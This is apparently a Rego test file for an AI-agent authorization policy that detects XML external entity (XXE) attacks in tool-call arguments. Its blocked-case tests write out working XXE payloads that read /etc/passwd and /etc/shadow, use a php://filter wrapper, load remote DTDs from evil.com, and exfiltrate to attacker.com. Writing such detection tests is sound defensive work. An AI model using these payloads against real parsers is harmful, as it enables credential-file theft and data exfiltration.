# Tests for XXE Detection Policy

package agentmesh.authz

import rego.v1

# Test: Clean XML should be allowed
test_clean_xml_allowed if {
    result := authz with input as {
        "method": "tools/call",
        "tool": {
            "name": "parse_xml",
            "arguments": {
                "content": "<root><item>Hello World</item></root>"
            }
        },
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == true
}

# Test: DOCTYPE with SYSTEM should be blocked
test_doctype_system_blocked if {
    result := authz with input as {
        "method": "tools/call",
        "tool": {
            "name": "xml_query",
            "arguments": {
                "xml": "<!DOCTYPE foo SYSTEM \"http://evil.com/xxe.dtd\"><root></root>"
            }
        },
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == false
}

# Test: DOCTYPE with PUBLIC should be blocked
test_doctype_public_blocked if {
    result := authz with input as {
        "method": "tools/call",
        "tool": {
            "name": "parse_xml",
            "arguments": {
                "content": "<!DOCTYPE foo PUBLIC \"-//OASIS//DTD\" \"http://evil.com/xxe.dtd\"><root></root>"
            }
        },
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == false
}

# Test: ENTITY declaration should be blocked
test_entity_declaration_blocked if {
    result := authz with input as {
        "method": "tools/call",
        "tool": {
            "name": "transform_xml",
            "arguments": {
                "xml": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><root>&xxe;</root>"
            }
        },
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == false
}

# Test: file:// protocol in XML should be blocked
test_file_protocol_xxe_blocked if {
    result := authz with input as {
        "method": "tools/call",
        "tool": {
            "name": "xml_parse",
            "arguments": {
                "data": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/shadow\">]><root>&xxe;</root>"
            }
        },
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == false
}

# Test: Parameter entity should be blocked
test_parameter_entity_blocked if {
    result := authz with input as {
        "method": "tools/call",
        "tool": {
            "name": "process_document",
            "arguments": {
                "content": "<!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"http://evil.com/xxe.dtd\">%xxe;]><root></root>"
            }
        },
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == false
}

# Test: PHP wrapper should be blocked
test_php_wrapper_blocked if {
    result := authz with input as {
        "method": "tools/call",
        "tool": {
            "name": "parse_xml",
            "arguments": {
                "xml": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"php://filter/convert.base64-encode/resource=/etc/passwd\">]><root>&xxe;</root>"
            }
        },
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == false
}

# Test: Out-of-band XXE should be blocked
test_oob_xxe_blocked if {
    result := authz with input as {
        "method": "tools/call",
        "tool": {
            "name": "xml_query",
            "arguments": {
                "payload": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://attacker.com/?data=secrets\">]><root>&xxe;</root>"
            }
        },
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == false
}

# Test: Non-XML tool should be allowed
test_non_xml_tool_allowed if {
    result := authz with input as {
        "method": "tools/call",
        "tool": {
            "name": "read_file",
            "arguments": {
                "path": "/home/user/notes.txt"
            }
        },
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == true
}

# Test: tools/list should be allowed
test_tools_list_xxe_allowed if {
    result := authz with input as {
        "method": "tools/list",
        "identity": {
            "spiffe_id": "spiffe://agentmesh.io/ns/agentmesh-eval/sa/test-agent"
        }
    }
    result.allow == true
}
